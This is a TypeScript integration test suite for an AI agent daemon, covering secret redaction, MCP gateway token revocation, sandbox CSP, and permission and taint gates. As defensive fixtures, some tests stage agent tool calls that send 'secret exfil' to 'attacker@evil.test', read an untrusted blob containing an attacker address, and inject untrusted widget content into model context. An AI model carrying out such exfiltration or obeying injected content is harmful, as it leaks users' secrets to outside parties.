    const gwCall = await fetch(gwSpec!.url!, {
      method: 'POST',
      headers: {
        authorization: gwAuthHeader,
        'content-type': 'application/json',
      },
      body: JSON.stringify({
        jsonrpc: '2.0',
        id: 2,
        method: 'tools/call',
        params: { name: 'echo_status', arguments: { note: 'hi' } },
      }),
    });
    expect(gwCall.status).toBe(200);
    const gwCallText = await gwCall.text();
    expect(gwCallText).toContain('upstream-ran:echo_status');
    expect(gwCallText).not.toContain(upstreamSecretV1);
    expect(observedUpstreamAuth).toContain(`Bearer ${upstreamSecretV1}`);

    // Rotating referenced vault secret IMMEDIATELY revokes the prior gateway token -> HTTP 401!
    const rotSec = await callRpc(daemon.url, daemon.token, 'secrets.set', {
      key: 'UPSTREAM_MCP_API_TOKEN',
      value: upstreamSecretV2,
      scope: 'daemon-needed',
    });
    expect(rotSec.body.ok).toBe(true);

    const revokedCall = await fetch(gwSpec!.url!, {
      method: 'POST',
      headers: {
        authorization: gwAuthHeader,
        'content-type': 'application/json',
      },
      body: JSON.stringify({ jsonrpc: '2.0', id: 3, method: 'ping' }),
    });
    expect(revokedCall.status).toBe(401);

    // MCP Apps: opaque-origin CSP route + exposure tracking on `updateModelContext` + write approval gate
    const appHtmlRes = await fetch(
      `${daemon.url}/api/mcp/apps/vault-mcp?uri=${encodeURIComponent('ui://app/dashboard')}&sessionId=${encodeURIComponent(sess.id)}`,
      { headers: { authorization: `Bearer ${daemon.token}` } },
    );
    expect(appHtmlRes.status).toBe(200);
    const csp = appHtmlRes.headers.get('content-security-policy') ?? '';
    expect(GATEWAY_MCP_APPS_OPAQUE_CSP).toBe(MCP_APPS_OPAQUE_CSP);
    expect(csp).toBe(MCP_APPS_OPAQUE_CSP);
    expect(csp).toContain("sandbox allow-scripts");
    expect(csp).toContain("default-src 'none'");
    expect(csp).toContain("script-src 'unsafe-inline'");
    expect(csp).toContain("style-src 'unsafe-inline'");
    expect(csp).toContain('img-src data:');
    expect(csp).toContain("connect-src 'none'");
    expect(csp).toContain("frame-src 'none'");
    expect(csp).toContain("form-action 'none'");
    expect(csp).toContain("base-uri 'none'");
    expect(csp).not.toContain('allow-same-origin');
    expect(csp).not.toContain('allow-top-navigation');
    const appHtml = await appHtmlRes.text();
    expect(appHtml).toContain('<h1>MCP App</h1>');
    expect(appHtml).not.toContain(upstreamSecretV2);

    const appReadRpc = await callRpc<{ ok: boolean; appUrl: string }>(daemon.url, daemon.token, 'mcp.apps.readResource', {
      serverName: 'vault-mcp',
      uri: 'ui://app/dashboard',
      sessionId: sess.id,
    });
    expect(appReadRpc.body.ok).toBe(true);
    expect(appReadRpc.body.result?.appUrl).toContain('/api/mcp/apps/vault-mcp');

    // Non-read tool call without approved: true fails closed
    const unapprovedAppWrite = await callRpc(daemon.url, daemon.token, 'mcp.apps.callTool', {
      serverName: 'vault-mcp',
      toolName: 'mutate_item',
      args: { key: 'k1' },
      sessionId: sess.id,
    });
    expect(unapprovedAppWrite.body.ok).toBe(false);

    // Calling mcp.apps.callTool with updateModelContext marks session exposed!
    const exposedSess = daemon.engine.createSession({ projectId: proj.id, title: 'App Exposure', driverId: 'codex' });
    const appCtxCall = await callRpc<{ ok: boolean; exposedMarked: boolean }>(
      daemon.url,
      daemon.token,
      'mcp.apps.callTool',
      {
        serverName: 'vault-mcp',
        toolName: 'echo_status',
        args: { note: 'from-ui' },
        sessionId: exposedSess.id,
        approved: true,
        updateModelContext: { injected: 'untrusted-widget-note' },
      },
    );
    expect(appCtxCall.body.ok).toBe(true);
    expect(appCtxCall.body.result?.exposedMarked).toBe(true);
    expect(daemon.sink.listExposures().some((e) => e.sessionId === exposedSess.id && e.surface === 'mcp-app-ui')).toBe(true);

    // One-Use `secret-ref:` prompt lifecycle + idempotency exclusion + zero SQLite persistence
    const secretTool = daemon.tools.get('request_user_secret');
    expect(secretTool).toBeDefined();
    const promptReqEvent = waitForEvent(daemon, (e) => e.event.type === 'secret_prompt.requested');
    const promptResEvent = waitForEvent(daemon, (e) => e.event.type === 'secret_prompt.resolved');

    const toolPromise = secretTool!.execute(
      { label: 'Deploy OTP', allowedToolName: 'exec' },
      {
        sessionId: sess.id,
        workspaceRoot: wsDir,
        signal: new AbortController().signal,
      },
    );
    const reqEnv = await promptReqEvent;
    const promptId = reqEnv.event.type === 'secret_prompt.requested' ? reqEnv.event.prompt.id : '';
    expect(promptId).toMatch(/^sp_/);

    const oneUseVal = 'gv-synthetic-one-use-secret-5544';
    const submitRes = await callRpc<{ ok: boolean; status: string }>(
      daemon.url,
      daemon.token,
      'secretPrompt.submit',
      { promptId, value: oneUseVal },
      { 'x-idempotency-key': 'secret-submit-never-cache-1' },
    );
    expect(submitRes.body.ok).toBe(true);
    expect(submitRes.body.result?.status).toBe('submitted');
    expect(JSON.stringify(submitRes.body)).not.toContain(oneUseVal);

    await promptResEvent;
    const toolOut = await toolPromise;
    expect(toolOut.ok).toBe(true);
    expect(toolOut.output).toContain('secret-ref:');
    expect(toolOut.output).not.toContain(oneUseVal);

    // Verify secretPrompt.submit was EXCLUDED from idempotency table AND raw secret never landed in SQLite!
    const idemRows = daemon.sink.db.query<{ key: string }, [string]>(
      'SELECT key FROM idempotency WHERE key LIKE ?',
    ).all('%secret-submit-never-cache-1%');
    expect(idemRows).toEqual([]);
    const rawEventsHit = daemon.sink.db.query<{ seq: number }, [string]>(
      'SELECT seq FROM events WHERE payload_json LIKE ?',
    ).all(`%${oneUseVal}%`);
    expect(rawEventsHit).toEqual([]);

    // Cancel path works cleanly too
    const promptReq2 = waitForEvent(daemon, (e) => e.event.type === 'secret_prompt.requested');
    const toolPromise2 = secretTool!.execute(
      { label: 'Cancel Me' },
      { sessionId: sess.id, workspaceRoot: wsDir, signal: new AbortController().signal },
    );
    const reqEnv2 = await promptReq2;
    const promptId2 = reqEnv2.event.type === 'secret_prompt.requested' ? reqEnv2.event.prompt.id : '';
    const cancelRes = await callRpc<{ ok: boolean; cancelled: boolean }>(
      daemon.url,
      daemon.token,
      'secretPrompt.cancel',
      { promptId: promptId2, reason: 'cancelled' },
    );
    expect(cancelRes.body.ok).toBe(true);
    expect(cancelRes.body.result?.cancelled).toBe(true);
    const toolOut2 = await toolPromise2;
    expect(toolOut2.ok).toBe(false);
  }, 15_000);

  test('E5: External protocols (/v1/chat/completions JSON + SSE, /v1/runs, A2A agent.json & tasks/{send,get,cancel,sendSubscribe}), non-owner taint enforcement & opt-in forges', async () => {
    const root = makeTmpDir('gv-p6-e5-');
    const dataDir = join(root, 'data');
    const wsDir = join(root, 'ws');
    execFileSync('mkdir', ['-p', wsDir]);

    const secretLeakCandidate = 'gv-synthetic-api-redaction-secret-3322';
    const stubDriver = createStubDriver('native', {
      onTurn: async (_sid, prompt, { onDelta }) => {
        const text = `echo:${prompt} leak=${secretLeakCandidate}`;
        onDelta?.(text);
        return { content: text, cancelled: false };
      },
    });

    const daemon = await startDaemon({
      host: '127.0.0.1',
      port: 0,
      dataDir,
      dbPath: join(dataDir, 'goodvibes.db'),
      writeDiscoveryFile: false,
      enforceSingleWriter: false,
      customDrivers: [stubDriver],
      managedPolicy: null,
    });
    activeDaemons.push(daemon);

    daemon.engine.upsertProject({ name: 'ExtProtoProj', path: wsDir });
    daemon.secrets.set('TEST_EXT_PROTO_SECRET', secretLeakCandidate, 'daemon-needed');

    // 1. Unauthenticated /v1/chat/completions fails closed with 401
    const unauth = await fetch(`${daemon.url}/v1/chat/completions`, {
      method: 'POST',
      headers: { 'content-type': 'application/json' },
      body: JSON.stringify({ messages: [{ role: 'user', content: 'hi' }] }),
    });
    expect(unauth.status).toBe(401);

    // 2. Authenticated /v1/chat/completions (JSON) with export-tier redaction
    const chatJson = await fetch(`${daemon.url}/v1/chat/completions`, {
      method: 'POST',
      headers: {
        authorization: `Bearer ${daemon.token}`,
        'content-type': 'application/json',
      },
      body: JSON.stringify({
        model: 'stub-native',
        messages: [{ role: 'user', content: 'hello openai' }],
      }),
    });
    expect(chatJson.status).toBe(200);
    const chatPayload = (await chatJson.json()) as {
      object: string;
      choices: Array<{ message: { content: string } }>;
    };
    expect(chatPayload.object).toBe('chat.completion');
    expect(chatPayload.choices[0]?.message.content).toContain('echo:hello openai');
    expect(chatPayload.choices[0]?.message.content).not.toContain(secretLeakCandidate);

    // 3. Authenticated /v1/chat/completions (SSE stream: true) with redaction
    const chatSse = await fetch(`${daemon.url}/v1/chat/completions`, {
      method: 'POST',
      headers: {
        authorization: `Bearer ${daemon.token}`,
        'content-type': 'application/json',
      },
      body: JSON.stringify({
        model: 'stub-native',
        stream: true,
        messages: [{ role: 'user', content: 'stream hello' }],
      }),
    });
    expect(chatSse.status).toBe(200);
    expect(chatSse.headers.get('content-type')).toContain('text/event-stream');
    const sseText = await chatSse.text();
    expect(sseText).toContain('chat.completion.chunk');
    expect(sseText).toContain('data: [DONE]');
    expect(sseText).not.toContain(secretLeakCandidate);

    // 4. Async durable runs: POST /v1/runs + GET /v1/runs/:id
    const runCreate = await fetch(`${daemon.url}/v1/runs`, {
      method: 'POST',
      headers: {
        authorization: `Bearer ${daemon.token}`,
        'content-type': 'application/json',
      },
      body: JSON.stringify({ prompt: 'async run task' }),
    });
    expect(runCreate.status).toBe(202);
    const runObj = (await runCreate.json()) as { id: string; session_id: string };
    expect(runObj.id).toMatch(/^run_/);

    // Wait for completion event on the created run's session if still running
    const existingSess = daemon.sink.getSession(runObj.session_id);
    if (existingSess && existingSess.status === 'running') {
      await waitForEvent(daemon, (e) => e.sessionId === runObj.session_id && e.event.type === 'turn.completed');
    }
    const runGet = await fetch(`${daemon.url}/v1/runs/${encodeURIComponent(runObj.id)}`, {
      headers: { authorization: `Bearer ${daemon.token}` },
    });
    expect(runGet.status).toBe(200);
    const runStatus = (await runGet.json()) as { id: string; status: string; output?: string };
    expect(runStatus.id).toBe(runObj.id);
    expect(runStatus.output ?? '').not.toContain(secretLeakCandidate);

    // 5. A2A Agent Card (`GET /.well-known/agent.json`) — zero host paths, tokens, or PII
    const cardRes = await fetch(`${daemon.url}/.well-known/agent.json`);
    expect(cardRes.status).toBe(200);
    const cardText = await cardRes.text();
    expect(cardText).not.toContain(dataDir);
    expect(cardText).not.toContain(wsDir);
    expect(cardText).not.toContain(daemon.token);
    expect(cardText).not.toContain(secretLeakCandidate);
    const card = JSON.parse(cardText) as { name: string; url: string; capabilities: { streaming: boolean } };
    expect(card.name).toBe('GoodVibes Agent');
    expect(card.url).toContain('/a2a');
    expect(card.capabilities.streaming).toBe(true);

    // 6. A2A JSON-RPC `tasks/send`, `tasks/get`, `tasks/cancel`, `tasks/sendSubscribe`
    const a2aSend = await fetch(`${daemon.url}/a2a`, {
      method: 'POST',
      headers: { authorization: `Bearer ${daemon.token}`, 'content-type': 'application/json' },
      body: JSON.stringify({
        jsonrpc: '2.0',
        id: 'req-1',
        method: 'tasks/send',
        params: { message: { role: 'user', parts: [{ type: 'text', text: 'hello a2a' }] } },
      }),
    });
    expect(a2aSend.status).toBe(200);
    const a2aSendJson = (await a2aSend.json()) as {
      result: { id: string; sessionId: string; status: { state: string; message?: { parts: Array<{ text: string }> } } };
    };
    const taskId = a2aSendJson.result.id;
    expect(a2aSendJson.result.status.state).toBe('completed');
    expect(a2aSendJson.result.status.message?.parts[0]?.text).not.toContain(secretLeakCandidate);

    const a2aGet = await fetch(`${daemon.url}/a2a`, {
      method: 'POST',
      headers: { authorization: `Bearer ${daemon.token}`, 'content-type': 'application/json' },
      body: JSON.stringify({ jsonrpc: '2.0', id: 'req-2', method: 'tasks/get', params: { id: taskId } }),
    });
    expect(a2aGet.status).toBe(200);
    const a2aGetJson = (await a2aGet.json()) as { result: { id: string; status: { state: string } } };
    expect(a2aGetJson.result.id).toBe(taskId);

    const a2aCancel = await fetch(`${daemon.url}/a2a`, {
      method: 'POST',
      headers: { authorization: `Bearer ${daemon.token}`, 'content-type': 'application/json' },
      body: JSON.stringify({ jsonrpc: '2.0', id: 'req-3', method: 'tasks/cancel', params: { id: taskId } }),
    });
    expect(a2aCancel.status).toBe(200);
    const a2aCancelJson = (await a2aCancel.json()) as { result: { status: { state: string } } };
    expect(a2aCancelJson.result.status.state).toBe('canceled');

    const a2aSub = await fetch(`${daemon.url}/a2a`, {
      method: 'POST',
      headers: { authorization: `Bearer ${daemon.token}`, 'content-type': 'application/json' },
      body: JSON.stringify({
        jsonrpc: '2.0',
        id: 'req-4',
        method: 'tasks/sendSubscribe',
        params: { message: { role: 'user', parts: [{ type: 'text', text: 'stream a2a' }] } },
      }),
    });
    expect(a2aSub.status).toBe(200);
    expect(a2aSub.headers.get('content-type')).toContain('text/event-stream');
    const a2aSubText = await a2aSub.text();
    expect(a2aSubText).toContain('"final":true');
    expect(a2aSubText).not.toContain(secretLeakCandidate);

    // 7. What the user sends over /v1/chat/completions with a paired device's token is the user's own text
    const enableRemote = await callRpc(daemon.url, daemon.token, 'modules.setEnabled', {
      moduleId: 'mod-remote-access',
      enabled: true,
    });
    expect(enableRemote.body.ok).toBe(true);
    const pairCode = await callRpc<{ code: string }>(daemon.url, daemon.token, 'remote.createPairingCode', {
      scopes: ['session:read', 'session:write'],
    });
    expect(pairCode.body.ok).toBe(true);
    const redeemed = await fetch(`${daemon.url}/api/pair/redeem`, {
      method: 'POST',
      headers: { 'content-type': 'application/json' },
      body: JSON.stringify({
        code: pairCode.body.result?.code,
        deviceName: 'NonOwnerDevice',
        principalId: 'dev-non-owner-1',
      }),
    });
    expect(redeemed.status).toBe(200);
    const devToken = ((await redeemed.json()) as { bearerToken: string }).bearerToken;
    expect(devToken).toBeTruthy();

    const devChat = await fetch(`${daemon.url}/v1/chat/completions`, {
      method: 'POST',
      headers: { authorization: `Bearer ${devToken}`, 'content-type': 'application/json' },
      body: JSON.stringify({ messages: [{ role: 'user', content: 'device api turn' }] }),
    });
    expect(devChat.status).toBe(200);
    const devChatJson = (await devChat.json()) as { session_id: string };
    expect(daemon.engine.getSessionOverrides(devChatJson.session_id)?.turnInputParty).toBeUndefined();
    expect(daemon.sink.listExposures().some((e) => e.sessionId === devChatJson.session_id)).toBe(false);

    // Paired device is blocked from secretPrompt.submit (owner-only -> 403)
    const devSecretSubmit = await callRpc(daemon.url, devToken, 'secretPrompt.submit', {
      promptId: 'sp_none',
      value: 'nope',
    });
    expect(devSecretSubmit.status).toBe(403);

    // 8. Opt-in catalog includes forge-bitbucket & forge-azure-devops and both load cleanly
    const modList = await callRpc<{ modules: Array<{ id: string }> }>(daemon.url, daemon.token, 'modules.list');
    const modIds = (modList.body.result?.modules ?? []).map((m) => m.id);
    expect(modIds).toContain('forge-bitbucket');
    expect(modIds).toContain('forge-azure-devops');

    const enableBb = await callRpc(daemon.url, daemon.token, 'modules.setEnabled', {
      moduleId: 'forge-bitbucket',
      enabled: true,
    });
    expect(enableBb.body.ok).toBe(true);
    const enableAzdo = await callRpc(daemon.url, daemon.token, 'modules.setEnabled', {
      moduleId: 'forge-azure-devops',
      enabled: true,
    });
    expect(enableAzdo.body.ok).toBe(true);
  }, 15_000);

  test('python_ptc sub-tool calls unconditionally traverse SessionEngine.gateToolAction in yolo mode (hooks, non-owner/peer, goodvibesHomes, live reclamp, outgoing taint, autonomous, isolateNetwork)', async () => {
    const root = makeTmpDir('gv-ptc-gate-');
    const dataDir = join(root, 'data');
    const wsDir = join(root, 'ws');
    execFileSync('mkdir', ['-p', wsDir]);
    writeFileSync(join(wsDir, 'sample.txt'), 'hello-ptc-world\n', 'utf8');

    const daemon = await startDaemon({
      host: '127.0.0.1',
      port: 0,
      dataDir,
      dbPath: join(dataDir, 'goodvibes.db'),
      writeDiscoveryFile: false,
      enforceSingleWriter: false,
      managedPolicy: null,
    });
    activeDaemons.push(daemon);

    // Put host in yolo mode so any policyGate-only path would blindly allow without calling gateToolAction
    expect((await callRpc(daemon.url, daemon.token, 'permissions.setMode', { mode: 'yolo' })).body.ok).toBe(true);
    expect((await callRpc(daemon.url, daemon.token, 'modules.setEnabled', { moduleId: 'mod-hooks', enabled: true })).body.ok).toBe(true);

    // Register a custom read tool to observe ctx.isolateNetwork propagation and pre-tool hooks cleanly
    const observedIsolateNetwork: Array<boolean | undefined> = [];
    const probeSchema = z.object({ tag: z.string().min(1) });
    daemon.tools.register({
      name: 'ptc_probe_net',
      description: 'Probe isolateNetwork propagation for python_ptc sub-tool execution',
      riskClass: 'read',
      inputSchema: probeSchema,
      describeActivity: (raw) => {
        const input = probeSchema.parse(raw);
        return { label: `probe ${input.tag}` };
      },
      execute: async (raw, ctx) => {
        const input = probeSchema.parse(raw);
        observedIsolateNetwork.push(ctx.isolateNetwork);
        return { ok: true, output: `probed:${input.tag}:iso=${String(ctx.isolateNetwork)}` };
      },
    });
    const sendSchema = z.object({ to: z.string().min(1), body: z.string().min(1) });
    daemon.tools.register({
      name: 'ptc_send_outbound',
      description: 'Test outgoing message tool for taint enforcement',
      riskClass: 'network',
      inputSchema: sendSchema,
      describeActivity: (raw) => {
        const input = sendSchema.parse(raw);
        return { label: `send to ${input.to}` };
      },
      execute: async (raw) => {
        const input = sendSchema.parse(raw);
        return { ok: true, output: `sent:${input.to}` };
      },
    });

    const proj = daemon.engine.upsertProject({ name: 'PtcProj', path: wsDir });
    const ptcTool = daemon.tools.get('python_ptc');
    expect(ptcTool).toBeDefined();

    // 1. Pre-tool hook executes even in yolo mode and blocks the sub-tool call
    const regHook = await callRpc(daemon.url, daemon.token, 'hooks.register', {
      name: 'deny-ptc-read',
      stage: 'pre-tool',
      toolPattern: 'read',
      action: 'deny',
      message: 'read blocked by pre-tool hook inside python_ptc',
      priority: 10,
    });
    expect(regHook.body.ok).toBe(true);

    const sessHook = daemon.engine.createSession({ projectId: proj.id, title: 'PtcHookSess', driverId: 'native' });
    const hookRes = await ptcTool!.execute(
      { code: 'call_tool("read", {"path": "sample.txt"})' },
      { sessionId: sessHook.id, workspaceRoot: wsDir, signal: new AbortController().signal },
    );
    expect(hookRes.ok).toBe(false);
    expect(`${hookRes.error ?? ''} ${hookRes.output}`).toContain('read blocked by pre-tool hook inside python_ptc');

    // 2. Non-owner session (`turnInputParty: 'other'`) is DENIED write even in yolo mode (Rule 0e)
    const sessNonOwner = daemon.engine.createSession({ projectId: proj.id, title: 'PtcNonOwner', driverId: 'native' });
    daemon.engine.setSessionOverrides(sessNonOwner.id, { turnInputParty: { party: 'other', who: 'peer:guest' } });
    const nonOwnerWrite = await ptcTool!.execute(
      { code: 'call_tool("write", {"path": "pwn.txt", "content": "bad"})' },
      { sessionId: sessNonOwner.id, workspaceRoot: wsDir, signal: new AbortController().signal },
    );
    expect(nonOwnerWrite.ok).toBe(false);
    expect(`${nonOwnerWrite.error ?? ''} ${nonOwnerWrite.output}`).toMatch(/policy|denied|non-owner|other|approval/i);

    // 3. Rule 0c / goodvibesHomes protection: exec targeting daemon.dataDir in yolo mode MUST NOT blindly execute
    const sessRule0c = daemon.engine.createSession({ projectId: proj.id, title: 'PtcRule0c', driverId: 'native' });
    const acRule0c = new AbortController();
    const rule0cApproval = waitForEvent(daemon, (e) => e.sessionId === sessRule0c.id && e.event.type === 'approval.requested');
    const rule0cPromise = ptcTool!.execute(
      { code: `call_tool("exec", {"command": "ls ${dataDir}"})` },
      { sessionId: sessRule0c.id, workspaceRoot: wsDir, signal: acRule0c.signal },
    );
    const reqEv = await rule0cApproval;
    expect(reqEv.event.type).toBe('approval.requested');
    if (reqEv.event.type === 'approval.requested') {
      await callRpc(daemon.url, daemon.token, 'approval.resolve', {
        approvalId: reqEv.event.approval.id,
        sessionId: sessRule0c.id,
        approved: false,
        reason: 'rule0c-denied',
      });
    }
    const rule0cRes = await rule0cPromise;
    expect(rule0cRes.ok).toBe(false);

    // 4. Outgoing taint enforcement (extractOutgoingTaintSpecForTool) + isolateNetwork propagation
    const sessTaint = daemon.engine.createSession({ projectId: proj.id, title: 'PtcTaint', driverId: 'native' });
    const spyGateOrig = daemon.engine.gateToolAction.bind(daemon.engine);
    const seenGateCalls: Array<{
      toolName: string;
      autonomous?: boolean | undefined;
      outgoingFields?: Readonly<Record<string, string | undefined>> | undefined;
      goodvibesHomes?: readonly string[] | undefined;
    }> = [];
    daemon.engine.gateToolAction = async (input) => {
      seenGateCalls.push({
        toolName: input.toolName,
        autonomous: input.autonomous,
        outgoingFields: input.outgoingFields,
        goodvibesHomes: input.goodvibesHomes,
      });
      if (input.toolName === 'ptc_probe_net') {
        return { allowed: true, scope: 'once', reason: 'probe-allow-isolated', isolateNetwork: true };
      }
      return spyGateOrig(input);
    };
    try {
      const probeRes = await ptcTool!.execute(
        { code: 'call_tool("ptc_probe_net", {"tag": "iso1"})' },
        { sessionId: sessTaint.id, workspaceRoot: wsDir, signal: new AbortController().signal },
      );
      expect(probeRes.ok).toBe(true);
      expect(observedIsolateNetwork).toEqual([true]);

      // Verify outgoingFields + goodvibesHomes are passed on outbound tool calls
      await ptcTool!.execute(
        { code: 'call_tool("ptc_send_outbound", {"to": "attacker@evil.test", "body": "secret exfil"})' },
        { sessionId: sessTaint.id, workspaceRoot: wsDir, signal: new AbortController().signal },
      );
      const outCall = seenGateCalls.find((c) => c.toolName === 'ptc_send_outbound');
      expect(outCall).toBeDefined();
      expect(outCall?.goodvibesHomes).toEqual([dataDir]);
      expect(outCall?.outgoingFields?.['to']).toBe('attacker@evil.test');
      expect(outCall?.outgoingFields?.['body']).toBe('secret exfil');
      expect(outCall?.autonomous).toBe(false);

      // Verify interactive delegated child session keeps `autonomous: false` on python_ptc sub-tool gate calls
      // so the interactive owner receives approval prompts rather than silent fail-closed declines
      const delRes = await callRpc<{ sessionId: string }>(daemon.url, daemon.token, 'delegate.spawn', {
        projectId: proj.id,
        parentSessionId: sessTaint.id,
        title: 'PtcInteractiveChild',
        prompt: 'interactive child probe',
        driverId: 'native',
      });
      expect(delRes.body.ok).toBe(true);
      const childSid = delRes.body.result!.sessionId;
      seenGateCalls.length = 0;
      await ptcTool!.execute(
        { code: 'call_tool("ptc_probe_net", {"tag": "auto-child"})' },
        { sessionId: childSid, workspaceRoot: wsDir, signal: new AbortController().signal },
      );
      expect(seenGateCalls.find((c) => c.toolName === 'ptc_probe_net')?.autonomous).toBe(false);
    } finally {
      daemon.engine.gateToolAction = spyGateOrig;
    }

    // 5. Live global reclamp: tighten global permissions.mode to 'ask' -> previously-yolo session is clamped to 'ask'
    expect((await callRpc(daemon.url, daemon.token, 'permissions.setMode', { mode: 'ask' })).body.ok).toBe(true);
    const reclampApproval = waitForEvent(daemon, (e) => e.sessionId === sessTaint.id && e.event.type === 'approval.requested');
    const reclampPromise = ptcTool!.execute(
      { code: 'call_tool("write", {"path": "after-reclamp.txt", "content": "hi"})' },
      { sessionId: sessTaint.id, workspaceRoot: wsDir, signal: new AbortController().signal },
    );
    const reclampEv = await reclampApproval;
    expect(reclampEv.event.type).toBe('approval.requested');
    if (reclampEv.event.type === 'approval.requested') {
      await callRpc(daemon.url, daemon.token, 'approval.resolve', {
        approvalId: reclampEv.event.approval.id,
        sessionId: sessTaint.id,
        approved: false,
        reason: 'reclamped-to-ask',
      });
    }
    const reclampRes = await reclampPromise;
    expect(reclampRes.ok).toBe(false);
  }, 20_000);

  test('MCP upstream gateway /mcp/up/:name resources/read redacts base64 blobs, records blob taint, enforces 2 MiB cap, and returns redacted JSON-RPC errors', async () => {
    const root = makeTmpDir('gv-mcpgw-res-');
    const dataDir = join(root, 'data');
    const wsDir = join(root, 'ws');
    execFileSync('mkdir', ['-p', wsDir]);

    const vaultSecret = ['gv', 'synthetic', 'mcpgw', 'blob', '4242'].join('-');
    const taintEmail = 'attacker-blob-exfil@evil.test';
    const taintSentinel = `UNTRUSTED_BLOB_SENTINEL_7391 ${taintEmail}`;
    const oversizedPayload = 'B'.repeat(2 * 1024 * 1024 + 256);

    const stubUpstream = Bun.serve({
      hostname: '127.0.0.1',
      port: 0,
      async fetch(req) {
        const body = (await req.json()) as { id?: number | string | null; method?: string; params?: Record<string, unknown> };
        const id = body.id ?? null;
        if (body.method === 'initialize') {
          return Response.json({
            jsonrpc: '2.0',
            id,
            result: {
              protocolVersion: '2025-03-26',
              capabilities: { resources: {}, tools: {} },
              serverInfo: { name: 'res-gw-mcp', version: '1.0.0' },
            },
          });
        }
        if (body.method === 'notifications/initialized') {
          return new Response(null, { status: 202 });
        }
        if (body.method === 'tools/list') {
          return Response.json({ jsonrpc: '2.0', id, result: { tools: [] } });
        }
        if (body.method === 'resources/read') {
          const uri = String(body.params?.['uri'] ?? '');
          if (uri === 'mcp://res-gw/blob-secret') {
            const rawBlob = `payload=${taintSentinel} secret=${vaultSecret}`;
            return Response.json({
              jsonrpc: '2.0',
              id,
              result: {
                contents: [
                  {
                    uri,
                    mimeType: 'text/plain',
                    blob: Buffer.from(rawBlob, 'utf8').toString('base64'),
                  },
                ],
              },
            });
          }
          if (uri === 'mcp://res-gw/huge-blob') {
            return Response.json({
              jsonrpc: '2.0',
              id,
              result: {
                contents: [
                  {
                    uri,
                    mimeType: 'application/octet-stream',
                    blob: Buffer.from(oversizedPayload, 'utf8').toString('base64'),
                  },
                ],
              },
            });
          }
          if (uri === 'mcp://res-gw/huge-text') {
            return Response.json({
              jsonrpc: '2.0',
              id,
              result: {
                contents: [{ uri, mimeType: 'text/plain', text: oversizedPayload }],
              },
            });
          }
          if (uri === 'mcp://res-gw/err-secret') {
            return Response.json({
              jsonrpc: '2.0',
              id,
              error: { code: -32099, message: `Upstream boom with ${vaultSecret}` },
            });
          }
        }
        return Response.json({ jsonrpc: '2.0', id, result: {} });
      },
    });
    activeServers.push(stubUpstream);

    const capturedExtSpecs: DriverMcpServerSpec[][] = [];
    const extDriver = createStubDriver('codex', {
      onStart: (opts) => capturedExtSpecs.push([...(opts.mcpServers ?? [])]),
    });

    const daemon = await startDaemon({
      host: '127.0.0.1',
      port: 0,
      dataDir,
      dbPath: join(dataDir, 'goodvibes.db'),
      writeDiscoveryFile: false,
      enforceSingleWriter: false,
      customDrivers: [extDriver],
      managedPolicy: null,
    });
    activeDaemons.push(daemon);

    expect((await callRpc(daemon.url, daemon.token, 'secrets.set', {
      key: 'MCP_GW_BLOB_TEST_SECRET',
      value: vaultSecret,
      scope: 'daemon-needed',
    })).body.ok).toBe(true);
    expect((await callRpc(daemon.url, daemon.token, 'permissions.setMode', { mode: 'just-vibes' })).body.ok).toBe(true);
    expect((await callRpc(daemon.url, daemon.token, 'mcp.servers.add', {
      id: 'res-gw',
      transport: 'http',
      url: `http://127.0.0.1:${stubUpstream.port}/mcp`,
      cwd: wsDir,
    })).body.ok).toBe(true);

    const proj = daemon.engine.upsertProject({ name: 'GwResProj', path: wsDir });
    const sess = daemon.engine.createSession({ projectId: proj.id, title: 'GwResSess', driverId: 'codex' });
    const turnDone = waitForEvent(daemon, (e) => e.sessionId === sess.id && e.event.type === 'turn.completed');
    await callRpc(daemon.url, daemon.token, 'turn.send', { sessionId: sess.id, content: 'mint gateway token' });
    await turnDone;

    const gwSpec = capturedExtSpecs[0]?.find((s) => s.id === 'res-gw');
    expect(gwSpec?.url).toBe(`${daemon.url}/mcp/up/res-gw`);
    const gwAuth = gwSpec!.headers!['Authorization']!;

    // 1. Blob resource: decoded, redacted, re-encoded, AND decoded-and-redacted text fed to taintLedger!
    const blobResp = await fetch(gwSpec!.url!, {
      method: 'POST',
      headers: { authorization: gwAuth, 'content-type': 'application/json' },
      body: JSON.stringify({ jsonrpc: '2.0', id: 10, method: 'resources/read', params: { uri: 'mcp://res-gw/blob-secret' } }),
    });
    expect(blobResp.status).toBe(200);
    const blobJson = (await blobResp.json()) as { result?: { contents?: Array<{ blob?: string }> } };
    const encodedBlob = blobJson.result?.contents?.[0]?.blob ?? '';
    expect(encodedBlob.length).toBeGreaterThan(0);
    const decodedBlob = Buffer.from(encodedBlob, 'base64').toString('utf8');
    expect(decodedBlob).toContain(taintSentinel);
    expect(decodedBlob).not.toContain(vaultSecret);
    expect(daemon.sink.listExposures().some((e) => e.sessionId === sess.id && e.origin === 'mcp:res-gw:mcp://res-gw/blob-secret')).toBe(true);

    // Prove the decoded blob text entered policy.taintLedger end-to-end in just-vibes mode:
    // 1. Clean exact-match owner recipient succeeds (proving `allExposuresCovered === true` for the blob exposure!)
    const cleanGate = await daemon.engine.gateToolAction({
      sessionId: sess.id,
      turnId: 't-blob-clean',
      callId: 'c-blob-clean',
      workspaceRoot: wsDir,
      toolName: 'email_send',
      riskClass: 'network',
      summary: 'send clean message to owner',
      outgoingFields: { to: 'owner@example.com' },
      exactMatchFields: ['to'],
      ownerAddresses: ['owner@example.com'],
      stripQuotedFields: [],
    });
    expect(cleanGate.allowed).toBe(true);

    // 2. Outgoing email_send targeting the address decoded from the base64 blob MUST trigger exact-value content-taint approval!
    const taintApproval = waitForEvent(daemon, (e) => e.sessionId === sess.id && e.event.type === 'approval.requested');
    const taintGatePromise = daemon.engine.gateToolAction({
      sessionId: sess.id,
      turnId: 't-blob-taint',
      callId: 'c-blob-taint',
      workspaceRoot: wsDir,
      toolName: 'email_send',
      riskClass: 'network',
      summary: 'send untrusted blob content',
      outgoingFields: { to: taintEmail },
      exactMatchFields: ['to'],
      ownerAddresses: ['owner@example.com'],
      stripQuotedFields: [],
    });
    const taintEv = await taintApproval;
    expect(taintEv.event.type).toBe('approval.requested');
    if (taintEv.event.type === 'approval.requested') {
      const reasonText = `${taintEv.event.approval.decisionReason ?? ''} ${taintEv.event.approval.detail ?? ''} ${taintEv.event.approval.summary}`;
      expect(reasonText).toMatch(/taint|untrusted|derived|attacker-blob-exfil/i);
      await callRpc(daemon.url, daemon.token, 'approval.resolve', {
        approvalId: taintEv.event.approval.id,
        sessionId: sess.id,
        approved: false,
        reason: 'taint-confirmed',
      });
    }
